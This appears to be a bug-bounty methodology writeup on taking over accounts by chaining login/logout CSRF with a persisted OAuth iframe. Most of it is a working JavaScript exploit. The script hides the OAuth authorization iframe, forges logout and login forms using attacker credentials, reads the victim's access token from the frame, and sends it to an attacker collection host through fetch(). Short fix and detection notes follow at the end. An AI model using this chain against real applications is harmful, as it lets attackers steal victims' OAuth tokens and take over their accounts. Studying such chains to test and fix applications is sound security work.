# Account Takeover via Login/Logout CSRF Chained with iframe Persistence and OAuth Token Exfiltration

Login/Logout CSRF becomes critical ATO when combined with OAuth flows. iframes loaded before session swap retain original content — including OAuth authorization pages — even after session changes. Attacker pre-loads victim's OAuth iframe, forces session swap via Login/Logout CSRF, reads victim token from persisted iframe. P1 — full ATO.

## Indicators

- Login endpoint accepts POST/GET without CSRF token or `state` param
- Logout triggerable cross-origin without CSRF token
- App doesn't invalidate existing iframes on session change
- OAuth auth pages rendered in iframes; token accessible via `window.name`, `location.hash`, or `contentWindow.location`
- Session cookies lack `SameSite=Strict`

## Exploitation Methodology

1. Confirm login/logout accept requests without anti-CSRF tokens via cross-origin test.
2. Map OAuth flow: find where authorization code/token appears.
3. Plan iframe pre-load: identify OAuth URL that issues token for victim's account.
4. **Pre-load OAuth iframe** — Create iframe pointing to victim's OAuth endpoint while victim authenticated.
5. **Logout CSRF** — Force victim out of session.
6. **Login CSRF** — Log victim into attacker account.
7. **Exfiltrate victim token** — OAuth iframe from step 4 still holds victim's auth data.

## Example Requests

### Logout CSRF (no token required)

```http
POST /logout HTTP/1.1
Host: target.example.com
Cookie: session=<victim_session>
Content-Type: application/x-www-form-urlencoded

# No CSRF token field — server accepts cross-origin logout
```

### OAuth authorization pre-load

```
GET /oauth/authorize?client_id=<CLIENT_ID>&response_type=token&redirect_uri=<REDIRECT_URI>&scope=<SCOPE>
Host: target.example.com
Cookie: session=<victim_session>   # Victim still authenticated at this point
```

## Exploit

```javascript
// Step 1: Pre-load victim's OAuth authorization page in iframe before session change
const victimOAuthIframe = document.createElement('iframe');
victimOAuthIframe.src = 'https://target.example.com/oauth/authorize'
    + '?client_id=CLIENT_ID'
    + '&response_type=token'
    + '&redirect_uri=https://target.example.com/callback'
    + '&scope=read';
victimOAuthIframe.style.display = 'none';
document.body.appendChild(victimOAuthIframe);

// Step 2: Logout CSRF — force victim out of session
const logoutForm = document.createElement('form');
logoutForm.method = 'POST';
logoutForm.action = 'https://target.example.com/logout';
document.body.appendChild(logoutForm);
logoutForm.submit();

// Step 3 (after logout): Login CSRF — establish attacker's session in victim's browser
setTimeout(() => {
    const loginForm = document.createElement('form');
    loginForm.method = 'POST';
    loginForm.action = 'https://target.example.com/login';
    const user = document.createElement('input');
    user.name = 'username'; user.value = 'attacker@attacker.example.com';
    const pass = document.createElement('input');
    pass.name = 'password'; pass.value = 'attacker_password';
    loginForm.appendChild(user);
    loginForm.appendChild(pass);
    document.body.appendChild(loginForm);
    loginForm.submit();
}, 1000);

// Step 4 (after login): Read victim's OAuth token from persisted iframe
setTimeout(() => {
    try {
        const victimToken = top.frames[0].location.hash; // e.g., #access_token=VICTIM_TOKEN
        fetch('https://attacker.example.com/collect?token=' + encodeURIComponent(victimToken));
    } catch (e) { }
}, 3000);
```

## Key Takeaways

- **iframe persistence** is core mechanism: iframes loaded before session change retain original session content even after outer page session changes.
- Login CSRF often overlooked vs Logout CSRF — always test login endpoint for missing `state`/anti-CSRF param.
- Logout → Login CSRF most powerful with OAuth framing: pre-loading OAuth iframe before swap captures victim token.
- Detection: `SameSite=Lax` blocks logout POST for cross-site form submissions.
- Fix: CSRF token on both login and logout; `SameSite=Lax`/`Strict` on session cookies; redirect top-level page on session change to invalidate all frames.
